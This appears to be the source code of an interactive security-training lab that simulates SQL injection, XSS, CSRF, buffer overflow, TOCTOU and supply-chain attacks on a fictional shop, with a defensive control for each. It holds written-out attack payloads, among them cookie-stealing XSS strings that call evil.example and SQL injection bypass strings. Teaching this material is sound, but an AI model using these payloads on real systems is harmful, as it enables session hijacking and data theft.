/* =========================================================
 * Application & web-application vulnerability simulator
 * for the Lesson 8 interactive lab.
 * Story: the student is the security tester of "ShopNova",
 * a fictional online shop (shop.example). Every workspace
 * button runs one of these commands; each emits a `web`
 * event that the animations and step checks read.
 * All names, domains, IPs and keys are fictional.
 * Free-text input is passed URL-encoded with a "v:" prefix.
 * ========================================================= */

import type { LabEvent, ShellCommand, SocInfo } from "./types";
import { fail, txt } from "./shell";

const ev = (kind: string, ok: boolean, info: SocInfo = {}): LabEvent => ({ type: "web", kind, ok, info });
const say = (text: string, events: LabEvent[], tone?: "ok" | "err") => ({ stdout: txt(text), events, tone });

/** Encode free text so it survives as one command argument (used by the workspaces). */
export const encArg = (s: string) =>
  "v:" + encodeURIComponent(s).replace(/[!'()*~]/g, (c) => "%" + c.charCodeAt(0).toString(16).toUpperCase());
/** Phone / Mac keyboards often turn ' into ’ — treat "smart" quotes as normal ones. */
const plainQuotes = (s: string) => s.replace(/[\u2018\u2019\u201A\u201B\u02BC\u0060\u00B4\uFF07]/g, "'").replace(/[\u201C\u201D\u201E\uFF02]/g, '"');
const decArg = (s: string | undefined) => {
  if (!s) return "";
  let v = s.startsWith("v:") ? s.slice(2) : s;
  try {
    v = decodeURIComponent(v);
  } catch {
    /* keep raw */
  }
  return plainQuotes(v);
};

/**
 * How the database sees input placed inside  … = '<input>'  .
 * The app adds its own closing quote, so  1' OR '1'='1  is complete SQL, and
 * 1' OR '1'='1' --  works too (-- hides that closing quote).
 * → "true": the condition is always true · "false": valid but false · "error": broken SQL
 */
function injectedCondition(input: string): "true" | "false" | "error" {
  const q = input.indexOf("'");
  if (q === -1) return "false";
  let tail = input.slice(q + 1);
  const c = tail.search(/--|#/);
  tail = c >= 0 ? tail.slice(0, c) : tail + "'"; // without a comment, the app's closing quote is still there
  // "OR" may touch the quotes: 1'OR'1'='1 is valid SQL too
  const m = /^\s*or(?:\s+|(?='))(?:'([^']*)'|(\w+))\s*=\s*(?:'([^']*)'|(\w+))\s*$/i.exec(tail);
  if (!m) return "error";
  return (m[1] ?? m[2]) === (m[3] ?? m[4]) ? "true" : "false";
}
const onOff = (v: string | undefined) => {
  if (v !== "on" && v !== "off") fail("use on|off");
  return v === "on";
};

/* ================= 1 · buffer overflow ================= */

export const BOF = { buffer: 8, saved: 4, ret: 4 } as const;
export const BOF_CELLS = BOF.buffer + BOF.saved + BOF.ret; // 16 bytes shown on the stack
/** classic exploit: shellcode in the buffer, filler over the saved frame, return address → buffer */
export const EXPLOIT_BYTES = ["\\x90", "\\x90", "\\x31", "\\xc0", "\\x50", "\\x68", "\\x2f", "\\x73", "A", "A", "A", "A", "\\x10", "\\xf0", "\\xff", "\\xbf"];
export const BUFFER_ADDR = "0xbffff010";
export const NORMAL_RET = "0x08048c4a";

/* ================= 2 · race / TOCTOU ================= */

export const WALLET_START = 100;

/* ================= 3 · injection / update ================= */

export const PROCESSES = [
  { id: "explorer", name: "explorer.exe", user: "sara", modules: ["ntdll.dll", "kernel32.dll", "shell32.dll"] },
  { id: "chrome", name: "chrome.exe", user: "sara", modules: ["ntdll.dll", "kernel32.dll", "chrome.dll"] },
  { id: "svchost", name: "svchost.exe", user: "SYSTEM", modules: ["ntdll.dll", "kernel32.dll", "rpcrt4.dll"] },
];
export const UPDATE = {
  app: "PDFView 4.2",
  version: "4.3",
  expectedPublisher: "PDFView Software Ltd",
  actualPublisher: "unknown (not signed with the vendor key)",
  expectedHash: "9a1f…c07e",
  actualHash: "e44b…1d93",
};

/* ================= 4 · SQL injection ================= */

export const USERS_TABLE = [
  { id: 1, username: "admin", password: "c1f9…a82d", role: "admin" },
  { id: 2, username: "alice", password: "pass123", role: "customer" },
  { id: 3, username: "bob", password: "qwerty", role: "customer" },
];
export const PRODUCTS = [
  { name: "Laptop Pro 14", price: "$1,199" },
  { name: "Phone X", price: "$799" },
  { name: "Headphones", price: "$149" },
];
export const SQLI_PAYLOADS = {
  bypass: "' OR '1'='1' --",
  admin: "admin' --",
  union: "x' UNION SELECT username, password FROM users --",
};

/* ================= 5 · XSS ================= */

export const SARA_COOKIE = "session=7f3a9c2e";
export const XSS_PAYLOADS = {
  normal: "Great laptop, fast delivery!",
  script: "<script>new Image().src='https://evil.example/c?'+document.cookie</script>",
  img: `<img src=x onerror="new Image().src='https://evil.example/c?'+document.cookie">`,
};
export const isScript = (s: string) => /<\s*script|on\w+\s*=|javascript:/i.test(s);
export const htmlEncode = (s: string) =>
  s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");

/* ================= 7 · cloud & supply chain ================= */

export const BUCKET_FILES = ["customers.csv", "orders-2026.csv", "db-backup.sql.gz"];
export const SBOM = [
  { name: "shopnova-web", version: "3.4.0", type: "application", deps: ["express", "log4j-core", "jquery"] },
  { name: "express", version: "4.19.2", type: "library", deps: [] },
  { name: "log4j-core", version: "2.14.1", type: "library", deps: [], cve: "CVE-2021-44228 (Log4Shell)", cvss: 10.0, fixed: "2.17.1" },
  { name: "jquery", version: "3.7.1", type: "library", deps: [] },
];

/* ================= 8 · scanning ================= */

export interface Finding {
  id: string;
  title: string;
  host: string;
  cve: string;
  cvss: number;
  credOnly: boolean;
  falsePositive?: boolean;
  /** what the logs / banner show when validating */
  evidence: string;
  /** remediation that works: patch or a compensating control */
  fix: "patch" | "control";
}
export const FINDINGS: Finding[] = [
  { id: "W1", title: "TLS 1.0 still enabled", host: "shop.example:443", cve: "—", cvss: 5.3, credOnly: false, evidence: "Handshake accepted with TLS 1.0.", fix: "patch" },
  { id: "W2", title: "Apache Struts 2 remote code execution", host: "web01", cve: "CVE-2017-5638", cvss: 10.0, credOnly: false, falsePositive: true, evidence: "web01 runs nginx + Node.js — no Apache Struts installed. Scanner matched a generic error page.", fix: "patch" },
  { id: "W3", title: "SQL injection in /search?q=", host: "shop-legacy", cve: "CWE-89", cvss: 9.8, credOnly: false, evidence: "Log shows: q=x' UNION SELECT … returned user rows.", fix: "patch" },
  { id: "W4", title: "Print Spooler RCE (PrintNightmare)", host: "files01", cve: "CVE-2021-34527", cvss: 8.8, credOnly: true, evidence: "Security update not installed; spooler service running.", fix: "patch" },
  { id: "W5", title: "End-of-life OS: Windows Server 2008 R2", host: "legacy-pos", cve: "EOL", cvss: 7.5, credOnly: true, evidence: "Vendor support ended — no more security patches.", fix: "control" },
  { id: "W6", title: "Outdated jQuery 1.12 (XSS)", host: "shop-legacy", cve: "CVE-2020-11022", cvss: 6.1, credOnly: true, evidence: "jquery-1.12.4.min.js loaded on every page.", fix: "patch" },
];
export const severity = (s: number) => (s >= 9 ? "Critical" : s >= 7 ? "High" : s >= 4 ? "Medium" : s > 0 ? "Low" : "None");

/* ================= state ================= */

/* ================= final mission · Partner Portal ================= */

/** The bug-bounty reports the student must reproduce and fix. */
export const PORTAL_REPORTS = [
  {
    id: "lookup",
    title: "Report 1 — Order lookup shows everyone's orders",
    text: "In “Order ID” I typed  1' OR '1'='1' --  and the page listed the orders of ALL partners, not only mine.",
  },
  {
    id: "notes",
    title: "Report 2 — Shared notes send partners to a fake login page",
    text: "Whenever I open the Shared notes page, my browser jumps to partner-login.example, which asks for my password.",
  },
  {
    id: "email",
    title: "Report 3 — Our payout account was changed",
    text: "I was logged in to the portal and clicked a link in an email about a “partner survey”. Later our payout bank account had been changed.",
  },
  {
    id: "invoice",
    title: "Report 4 — Invoices download without logging in",
    text: "I pasted an invoice link into a private browser window (not logged in) and the PDF downloaded.",
  },
] as const;

/** One panel of controls — only one is the real fix for each report. */
export const PORTAL_CONTROLS = [
  { id: "param", label: "Parameterized queries", sub: "SQL and input sent separately" },
  { id: "encode", label: "Output encoding", sub: "user text is shown, never run" },
  { id: "csrf", label: "Anti-CSRF tokens", sub: "secret token in every form" },
  { id: "private", label: "Private storage", sub: "invoice files need an authorized request" },
  { id: "httponly", label: "HttpOnly cookies", sub: "JavaScript can't read the session cookie" },
  { id: "lockout", label: "Account lockout", sub: "lock after 5 failed logins" },
  { id: "bounds", label: "Bounds checking", sub: "no writes past a buffer's end" },
  { id: "signing", label: "Code-signature check", sub: "only signed updates install" },
] as const;
export type PortalControl = (typeof PORTAL_CONTROLS)[number]["id"];

export const PORTAL_ORDERS = [
  { id: "1001", partner: "Gulf Traders (you)", total: "1,240 KWD" },
  { id: "1002", partner: "Gulf Traders (you)", total: "310 KWD" },
  { id: "2044", partner: "Desert Foods", total: "8,900 KWD" },
  { id: "3107", partner: "Bay Electronics", total: "15,400 KWD" },
  { id: "4410", partner: "Coral Pharma", total: "22,050 KWD" },
];
export const PORTAL_NOTE = `Meeting moved to Sunday <script>location='https://partner-login.example/'</script>`;
export const PAYOUT_REAL = "KW81 GULF 0000 1234 5678";
export const PAYOUT_ATTACKER = "KW99 EVIL 0000 6666 0000";

/** Why a switched-on control did NOT fix a report (when it is the wrong one). */
const DECOY: Partial<Record<PortalControl, string>> = {
  httponly: "HttpOnly only hides the cookie — this attack doesn't need it.",
  lockout: "Account lockout stops password guessing — that's not what happens here.",
  bounds: "Bounds checking stops memory overflows — not this web attack.",
  signing: "Code signing protects updates — not this web attack.",
};

export interface WebState {
  bof: { bounds: boolean; safeLang: boolean };
  race: { lock: boolean; atomic: boolean };
  inj: { edr: boolean; verify: boolean };
  sqli: { param: boolean };
  xss: { encode: boolean; httpOnly: boolean; reviews: string[]; stolen: string[] };
  csrf: { token: boolean; samesite: boolean; loggedIn: boolean; balance: number; history: string[] };
  cloud: { bucketPublic: boolean; casb: boolean; sbom: boolean; updated: boolean };
  vuln: { scanned: "" | "noncred" | "cred"; fp: string[]; fixed: Record<string, "patch" | "control">; rescanned: boolean };
  portal: { controls: Record<PortalControl, boolean>; payout: string };
}

export function newWebState(): WebState {
  return {
    bof: { bounds: false, safeLang: false },
    race: { lock: false, atomic: false },
    inj: { edr: false, verify: false },
    sqli: { param: false },
    xss: { encode: false, httpOnly: false, reviews: ["Love it — 5 stars. (Omar)"], stolen: [] },
    csrf: { token: false, samesite: false, loggedIn: true, balance: 5000, history: [] },
    cloud: { bucketPublic: true, casb: false, sbom: false, updated: false },
    vuln: { scanned: "", fp: [], fixed: {}, rescanned: false },
    portal: {
      controls: Object.fromEntries(PORTAL_CONTROLS.map((c) => [c.id, false])) as Record<PortalControl, boolean>,
      payout: PAYOUT_REAL,
    },
  };
}

/* ================= SQL helpers ================= */

type Seg = [kind: "code" | "data" | "inject" | "comment", text: string];

/** Splits user input into the harmless part and the part that escapes the quotes. */
function inputSegs(v: string, param: boolean): Seg[] {
  if (param) return [["data", v]];
  const q = v.indexOf("'");
  if (q === -1) return [["data", v]];
  return [
    ["data", v.slice(0, q)],
    ["inject", v.slice(q)],
  ].filter(([, t]) => t) as Seg[];
}
/** Everything after the first SQL comment marker is ignored by the database. */
function applyComment(segs: Seg[]): Seg[] {
  const out: Seg[] = [];
  let commented = false;
  for (const [k, t] of segs) {
    if (commented) {
      out.push(["comment", t]);
      continue;
    }
    const m = k === "inject" ? t.search(/--|#/) : -1;
    if (m >= 0) {
      if (m > 0) out.push([k, t.slice(0, m)]);
      out.push(["comment", t.slice(m)]);
      commented = true;
    } else out.push([k, t]);
  }
  return out;
}
const segInfo = (segs: Seg[]) => ({ segKind: segs.map((s) => s[0]), segText: segs.map((s) => s[1]) });

export type QuerySeg = Seg;
/** The login query exactly as the app builds it (used for the live preview too). */
export function buildLoginQuery(u: string, p: string, param: boolean): Seg[] {
  if (param) return [["code", "SELECT * FROM users WHERE username = ? AND password = ?"]];
  return applyComment([
    ["code", "SELECT * FROM users WHERE username = '"],
    ...inputSegs(u, false),
    ["code", "' AND password = '"],
    ...inputSegs(p.replace(/[^']/g, "•"), false),
    ["code", "'"],
  ]);
}
export function buildSearchQuery(q: string, param: boolean): Seg[] {
  if (param) return [["code", "SELECT name, price FROM products WHERE name LIKE ?"]];
  return applyComment([["code", "SELECT name, price FROM products WHERE name LIKE '%"], ...inputSegs(q, false), ["code", "%'"]]);
}

/** Very small evaluator for the injected username (enough for the classic payloads). */
function evalLogin(u: string, p: string): { result: "ok" | "fail" | "bypass" | "error" | "precedence"; as?: string } {
  const q = u.indexOf("'");
  if (q === -1) {
    const row = USERS_TABLE.find((r) => r.username === u && r.password === p);
    return row ? { result: "ok", as: row.username } : { result: "fail" };
  }
  const before = u.slice(0, q);
  const after = u.slice(q + 1);
  const comment = /--|#/.test(after);
  const taut = /\bor\b\s*('?)(\w+)\1\s*=\s*('?)(\w+)\3/i.exec(after);
  const isTaut = !!taut && taut[2] === taut[4];
  if (isTaut && comment) return { result: "bypass", as: USERS_TABLE[0].username };
  if (isTaut) return { result: "precedence" };
  if (comment) {
    const row = USERS_TABLE.find((r) => r.username === before);
    return row ? { result: "bypass", as: row.username } : { result: "fail" };
  }
  return { result: "error" };
}

/* ================= commands ================= */

export function webCommands(s: WebState): Record<string, ShellCommand> {
  return {
    /* ---------- 1. buffer overflow ---------- */
    bof: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "bounds" && a !== "safelang") fail("usage: bof set bounds|safelang on|off");
        const on = onOff(b);
        if (a === "bounds") s.bof.bounds = on;
        else s.bof.safeLang = on;
        const label = a === "bounds" ? "Bounds checking (copy at most 8 bytes)" : "Type-safe language (memory-safe)";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("bof-set", on, { id: a, on, label })]);
      }
      if (action !== "send") return fail("usage: bof send <input>|exploit");
      const exploit = a === "exploit";
      const input = exploit ? "" : decArg(a).slice(0, 40);
      const cells = exploit ? [...EXPLOIT_BYTES] : Array.from(input);
      const len = cells.length;

      let result: "ok" | "overwrite-frame" | "crash" | "shell" | "truncated" | "exception";
      if (len <= BOF.buffer) result = "ok";
      else if (s.bof.safeLang) result = "exception";
      else if (s.bof.bounds) result = "truncated";
      else if (exploit) result = "shell";
      else if (len <= BOF.buffer + BOF.saved) result = "overwrite-frame";
      else result = "crash";

      const written = result === "truncated" ? cells.slice(0, BOF.buffer - 1).concat("\\0") : result === "exception" ? [] : cells.slice(0, BOF_CELLS);
      const retCells = written.slice(BOF.buffer + BOF.saved, BOF_CELLS);
      const ret =
        result === "shell"
          ? BUFFER_ADDR
          : retCells.length
          ? "0x" + retCells.map((c) => (c.startsWith("\\x") ? c.slice(2) : c.charCodeAt(0).toString(16).padStart(2, "0"))).reverse().join("").padStart(8, "?")
          : NORMAL_RET;
      const text = {
        ok: `Copied ${len} byte(s) into name[8]. The return address is untouched → the program continues normally.`,
        "overwrite-frame": `${len} bytes into an 8-byte buffer: ${len - BOF.buffer} byte(s) spilled into the saved frame pointer → unstable program.`,
        crash: `${len} bytes into an 8-byte buffer! The return address was overwritten with ${ret} → the CPU jumps there → Segmentation fault (crash = DoS).`,
        shell: `Return address overwritten with ${BUFFER_ADDR} (the start of the buffer) → the CPU runs the attacker's shellcode → shell as the app's user!`,
        truncated: `Bounds check: only 7 bytes + terminator copied. The extra ${len - (BOF.buffer - 1)} byte(s) were dropped → return address safe.`,
        exception: `Type-safe language: writing past the end of the array throws an exception (IndexOutOfRange) → nothing is overwritten.`,
      }[result];
      const safe = result === "ok" || result === "truncated" || result === "exception";
      return say(text, [ev("bof", safe, { id: exploit ? "exploit" : "input", input: exploit ? "shellcode + filler + return address" : input, len, cells: written, ret, result })], safe ? "ok" : "err");
    },

    /* ---------- 2. race condition / TOCTOU ---------- */
    race: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "lock") fail("usage: race set lock on|off");
        s.race.lock = onOff(b);
        return say(`Locking (atomic transaction): ${s.race.lock ? "ON" : "OFF"}`, [ev("race-set", s.race.lock, { id: "lock", on: s.race.lock, label: "Lock the balance during check + withdraw" })]);
      }
      if (action !== "withdraw" || (a !== "single" && a !== "double")) return fail("usage: race withdraw single|double");
      let bal = WALLET_START;
      const tl: string[] = []; // "thread|text|state"
      let paid = 0;
      if (a === "single") {
        tl.push(`A|check balance: $${bal} ≥ $100 ✓|ok`);
        bal -= 100;
        paid += 100;
        tl.push(`A|withdraw $100 → balance $${bal}|ok`);
      } else if (!s.race.lock) {
        tl.push(`A|check balance: $${bal} ≥ $100 ✓|ok`);
        tl.push(`B|check balance: $${bal} ≥ $100 ✓ (same moment!)|warn`);
        bal -= 100;
        paid += 100;
        tl.push(`A|withdraw $100 → balance $${bal}|ok`);
        bal -= 100;
        paid += 100;
        tl.push(`B|withdraw $100 → balance $${bal}|bad`);
      } else {
        tl.push(`A|🔒 lock wallet · check $${bal} ≥ $100 ✓|ok`);
        tl.push(`B|waits for the lock…|wait`);
        bal -= 100;
        paid += 100;
        tl.push(`A|withdraw $100 → balance $${bal} · 🔓 unlock|ok`);
        tl.push(`B|🔒 lock · check $${bal} ≥ $100 ✗ → refused|ok`);
      }
      const raced = bal < 0;
      return say(
        raced
          ? `Race condition! Both requests passed the check before either withdrew. Paid out $${paid} from a $${WALLET_START} card → balance $${bal}.`
          : a === "double"
          ? `The lock made the two requests run one after the other: the second one was refused. Balance $${bal}.`
          : `One withdrawal of $100 → balance $${bal}.`,
        [ev("race", !raced, { id: a, timeline: tl, balance: bal, paid, lock: s.race.lock })],
        raced ? "err" : "ok"
      );
    },
    toctou: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "atomic") fail("usage: toctou set atomic on|off");
        s.race.atomic = onOff(b);
        return say(`Open first, then check the opened file: ${s.race.atomic ? "ON" : "OFF"}`, [ev("toctou-set", s.race.atomic, { id: "atomic", on: s.race.atomic, label: "Check the file you actually opened (no gap)" })]);
      }
      if (action !== "run" || (a !== "normal" && a !== "attack")) return fail("usage: toctou run normal|attack");
      const tl: string[] = [];
      let leaked = false;
      if (a === "normal") {
        tl.push("job|CHECK: /tmp/report.txt is owned by sara ✓|ok");
        tl.push("job|USE: open /tmp/report.txt → print the sales report|ok");
      } else if (!s.race.atomic) {
        tl.push("job|CHECK: /tmp/report.txt is owned by sara ✓|ok");
        tl.push("attacker|swap: /tmp/report.txt → link to /etc/shadow|bad");
        tl.push("job|USE: open /tmp/report.txt (as root) → prints /etc/shadow!|bad");
        leaked = true;
      } else {
        tl.push("job|open /tmp/report.txt (no-follow) → file handle #3|ok");
        tl.push("attacker|swap: /tmp/report.txt → link to /etc/shadow|bad");
        tl.push("job|CHECK handle #3: it is a link, not sara's file ✗ → refuse|ok");
      }
      return say(
        leaked
          ? "TOCTOU! The file was checked at one moment and used at another. The attacker swapped it in the gap → root printed /etc/shadow (password hashes)."
          : a === "attack"
          ? "No gap to abuse: the job checks the file it already opened, so the swapped link is detected and refused."
          : "Normal run: the report was printed.",
        [ev("toctou", !leaked, { id: a, timeline: tl, leaked, atomic: s.race.atomic })],
        leaked ? "err" : "ok"
      );
    },

    /* ---------- 3. memory injection / malicious update ---------- */
    inject: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "edr") fail("usage: inject set edr on|off");
        s.inj.edr = onOff(b);
        return say(`EDR memory protection: ${s.inj.edr ? "ON" : "OFF"}`, [ev("inject-set", s.inj.edr, { id: "edr", on: s.inj.edr, label: "EDR watches process memory & injected threads" })]);
      }
      const proc = PROCESSES.find((p) => p.id === a);
      if (action !== "dll" || !proc) return fail("usage: inject dll <process>");
      const blocked = s.inj.edr;
      return say(
        blocked
          ? `EDR: blocked a remote thread writing evil.dll into ${proc.name} (unsigned code in memory) → alert raised, process protected.`
          : `evil.dll is now running INSIDE ${proc.name}. Task Manager only shows ${proc.name} — the malware hides in a trusted process and gets its rights (${proc.user}).`,
        [ev("inject", blocked, { id: proc.id, proc: proc.name, user: proc.user, modules: proc.modules, blocked })],
        blocked ? "ok" : "err"
      );
    },
    update: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "verify") fail("usage: update set verify on|off");
        s.inj.verify = onOff(b);
        return say(`Verify the update's digital signature: ${s.inj.verify ? "ON" : "OFF"}`, [ev("update-set", s.inj.verify, { id: "verify", on: s.inj.verify, label: "Check the code signature & hash before installing" })]);
      }
      if (action !== "install") return fail("usage: update install");
      const blocked = s.inj.verify;
      return say(
        blocked
          ? `Signature check FAILED: publisher "${UPDATE.actualPublisher}", hash ${UPDATE.actualHash} ≠ vendor hash ${UPDATE.expectedHash} → update refused.`
          : `${UPDATE.app} → ${UPDATE.version} installed… it also installed a backdoor. The vendor's build server was hacked, so the "official" update carried malware.`,
        [ev("update", blocked, { id: "install", blocked, ...UPDATE })],
        blocked ? "ok" : "err"
      );
    },

    /* ---------- 4. SQL injection ---------- */
    sqli: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "param") fail("usage: sqli set param on|off");
        s.sqli.param = onOff(b);
        return say(`Parameterized queries: ${s.sqli.param ? "ON" : "OFF"}`, [ev("sqli-set", s.sqli.param, { id: "param", on: s.sqli.param, label: "Prepared statements: input is always data" })]);
      }
      const param = s.sqli.param;
      if (action === "login") {
        const u = decArg(a);
        const p = decArg(b);
        const injected = u.includes("'") || p.includes("'");
        const segs = buildLoginQuery(u, p, param);
        let r: ReturnType<typeof evalLogin>;
        if (param) {
          const row = USERS_TABLE.find((x) => x.username === u && x.password === p);
          r = row ? { result: "ok", as: row.username } : { result: "fail" };
        } else r = evalLogin(u, p);
        const text = {
          ok: `200 OK — logged in as ${r.as}.`,
          fail: param && injected ? `Login failed. The database searched for a user literally named "${u}" — the quote is just a character.` : "Login failed: wrong username or password.",
          bypass: `Logged in as ${r.as?.toUpperCase()} without the password! The quote ended the string, the rest became SQL code, and -- commented out the password check.`,
          precedence: "Login failed: AND is evaluated before OR, so the password check still applies. Add -- to comment out the rest of the query.",
          error: "500 — SQL syntax error: unterminated quoted string. (Errors like this tell an attacker the input reaches the SQL query.)",
        }[r.result];
        return say(text, [
          ev("sqli-login", !(r.result === "bypass"), {
            id: "login",
            user: u,
            pass: p.replace(/./g, "•"),
            result: r.result,
            as: r.as ?? "",
            param,
            injected,
            params: param ? [u, p.replace(/./g, "•")] : [],
            ...segInfo(segs),
          }),
        ], r.result === "ok" ? "ok" : r.result === "bypass" || r.result === "error" ? "err" : undefined);
      }
      if (action === "search") {
        const q = decArg(a);
        const segs = buildSearchQuery(q, param);
        let rows = PRODUCTS.filter((x) => x.name.toLowerCase().includes(q.toLowerCase())).map((x) => `${x.name} | ${x.price}`);
        let leaked = false;
        let result = "ok";
        if (!param && q.includes("'")) {
          if (/union\s+select/i.test(q) && /--|#/.test(q)) {
            const before = q.slice(0, q.indexOf("'")).toLowerCase();
            rows = PRODUCTS.filter((x) => x.name.toLowerCase().includes(before)).map((x) => `${x.name} | ${x.price}`);
            rows.push(...USERS_TABLE.map((x) => `${x.username} | ${x.password}`));
            leaked = true;
            result = "union";
          } else {
            rows = [];
            result = "error";
          }
        }
        return say(
          leaked
            ? `UNION attack: the query returned the products AND the users table (usernames + passwords) in the same result list.`
            : result === "error"
            ? "500 — SQL syntax error near the quote."
            : rows.length
            ? `${rows.length} result(s).`
            : param && q.includes("'")
            ? `0 results — with parameters the database looked for a product literally named "${q}".`
            : "0 results.",
          [ev("sqli-search", !leaked, { id: "search", q, rows, leaked, result, param, params: param ? [`%${q}%`] : [], ...segInfo(segs) })],
          leaked || result === "error" ? "err" : undefined
        );
      }
      return fail("usage: sqli login <user> <pass> | sqli search <text> | sqli set param on|off");
    },

    /* ---------- 5. XSS ---------- */
    xss: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "encode" && a !== "httponly") fail("usage: xss set encode|httponly on|off");
        const on = onOff(b);
        if (a === "encode") s.xss.encode = on;
        else s.xss.httpOnly = on;
        const label = a === "encode" ? "Output encoding (< becomes &lt;)" : "HttpOnly cookie (scripts can't read it)";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("xss-set", on, { id: a, on, label })]);
      }
      if (action === "post") {
        const t = decArg(a).slice(0, 200);
        if (!t.trim()) fail("Write a review first.");
        s.xss.reviews.push(t);
        const mal = isScript(t);
        return say(
          mal
            ? "Review saved to the database — including the <script>. Nothing happens yet: it runs when another user opens the page."
            : "Review saved and shown as normal text.",
          [ev("xss-post", true, { id: "post", text: t, malicious: mal, count: s.xss.reviews.length })],
          undefined
        );
      }
      if (action === "view" || action === "link") {
        const source = action === "view" ? "stored" : "reflected";
        const payloads = action === "view" ? s.xss.reviews.filter(isScript) : [XSS_PAYLOADS.script];
        const runs = payloads.length > 0 && !s.xss.encode;
        const cookie = s.xss.httpOnly ? "" : SARA_COOKIE;
        if (runs) s.xss.stolen.push(cookie || "(empty)");
        const text = !payloads.length
          ? "Sara opened the page: only normal reviews — nothing ran."
          : s.xss.encode
          ? `Output encoding: the browser shows the text ${htmlEncode(payloads[0]).slice(0, 40)}… — it is displayed, not executed.`
          : cookie
          ? `The script ran in SARA's browser and sent her cookie to evil.example → the attacker received "${cookie}" and can take over her session.`
          : "The script ran, but the cookie is HttpOnly → document.cookie is empty → the attacker received nothing. (The script still ran — fix the root cause.)";
        return say(
          text,
          [ev(`xss-${action}`, !(runs && cookie), { id: source, source, ran: runs, stolen: runs ? cookie : "", encoded: s.xss.encode, httpOnly: s.xss.httpOnly, payload: payloads[0] ?? "", reviews: s.xss.reviews })],
          runs && cookie ? "err" : "ok"
        );
      }
      return fail("usage: xss post <text> | xss view | xss link | xss set …");
    },

    /* ---------- 6. CSRF ---------- */
    csrf: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "token" && a !== "samesite") fail("usage: csrf set token|samesite on|off");
        const on = onOff(b);
        if (a === "token") s.csrf.token = on;
        else s.csrf.samesite = on;
        const label = a === "token" ? "Anti-CSRF token in every form" : "SameSite=Strict session cookie";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("csrf-set", on, { id: a, on, label })]);
      }
      if (action === "login" || action === "logout") {
        s.csrf.loggedIn = action === "login";
        return say(s.csrf.loggedIn ? "Sara logged in to bank.example — the browser now holds her session cookie." : "Sara logged out — the session cookie is gone.", [ev("csrf-auth", true, { id: action, loggedIn: s.csrf.loggedIn })]);
      }
      if (action === "transfer" || action === "prize") {
        const fromAttacker = action === "prize";
        const to = fromAttacker ? "attacker" : a || "ali";
        const amount = fromAttacker ? 1000 : Number(b) || 100;
        const cookieSent = s.csrf.loggedIn && !(fromAttacker && s.csrf.samesite);
        const tokenOk = !s.csrf.token || !fromAttacker; // the real bank page includes the token
        let result: "done" | "no-session" | "no-token" | "samesite";
        if (!s.csrf.loggedIn) result = "no-session";
        else if (fromAttacker && s.csrf.samesite) result = "samesite";
        else if (!tokenOk) result = "no-token";
        else result = "done";
        if (result === "done") {
          s.csrf.balance -= amount;
          s.csrf.history.push(`$${amount} → ${to}${fromAttacker ? "  (Sara never clicked this!)" : ""}`);
        }
        const text = {
          done: fromAttacker
            ? `CSRF! The prize page silently submitted a form to bank.example. The browser attached Sara's cookie, so the bank sent $${amount} to the attacker.`
            : `Transfer of $${amount} to ${to} done (cookie${s.csrf.token ? " + CSRF token" : ""} sent).`,
          "no-session": "The forged request reached the bank without a session cookie → 401 Not logged in. CSRF only works while the victim is logged in.",
          "no-token": "403 Forbidden — the request has no valid anti-CSRF token. The attacker's page cannot read the secret token from the bank's page.",
          samesite: "The browser did NOT attach the SameSite=Strict cookie to a request started by another site → 401. Attack failed.",
        }[result];
        return say(
          text,
          [ev(`csrf-${action}`, !(fromAttacker && result === "done"), { id: action, to, amount, result, cookieSent, token: s.csrf.token, samesite: s.csrf.samesite, loggedIn: s.csrf.loggedIn, balance: s.csrf.balance })],
          fromAttacker && result === "done" ? "err" : "ok"
        );
      }
      return fail("usage: csrf transfer <to> <amount> | csrf prize | csrf login|logout | csrf set …");
    },

    /* ---------- 7. cloud & supply chain ---------- */
    cloud: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "set") {
        if (a !== "public") fail("usage: cloud set public on|off");
        s.cloud.bucketPublic = onOff(b);
        return say(`Bucket shop-backups: ${s.cloud.bucketPublic ? "PUBLIC (anyone with the URL)" : "PRIVATE (only authorized roles)"}`, [ev("cloud-set", !s.cloud.bucketPublic, { id: "public", on: s.cloud.bucketPublic, label: s.cloud.bucketPublic ? "Bucket is public" : "Bucket is private" })]);
      }
      if (action === "browse") {
        const open = s.cloud.bucketPublic;
        return say(
          open
            ? `GET https://shop-backups.storage.example/ → 200 OK\n${BUCKET_FILES.join("\n")}\nDownloaded customers.csv (12,480 customers: names, emails, addresses).`
            : "GET https://shop-backups.storage.example/ → 403 AccessDenied",
          [ev("cloud-browse", !open, { id: "browse", open, files: BUCKET_FILES })],
          open ? "err" : "ok"
        );
      }
      return fail("usage: cloud browse | cloud set public on|off");
    },
    casb: async ({ args }) => {
      const [action, a] = args;
      if (action === "set") {
        s.cloud.casb = onOff(a);
        return say(`CASB policy "No customer data in unsanctioned apps": ${s.cloud.casb ? "ON" : "OFF"}`, [ev("casb-set", s.cloud.casb, { id: "casb", on: s.cloud.casb, label: "CASB sits between users and cloud apps" })]);
      }
      if (action !== "upload") return fail("usage: casb upload | casb set on|off");
      const blocked = s.cloud.casb;
      return say(
        blocked
          ? "CASB: FileDrop is an unsanctioned app and customers.xlsx contains customer data → upload BLOCKED, the user is told to use the company drive."
          : "customers.xlsx uploaded to FileDrop (a personal file-sharing app IT never approved = shadow IT). The company has no control over it now.",
        [ev("casb-upload", blocked, { id: "upload", blocked })],
        blocked ? "ok" : "err"
      );
    },
    sbom: async ({ args }) => {
      const [action, a] = args;
      if (action === "generate") {
        s.cloud.sbom = true;
        const comps = SBOM.map((c) => `${c.name}@${c.name === "log4j-core" && s.cloud.updated ? "2.17.1" : c.version}`);
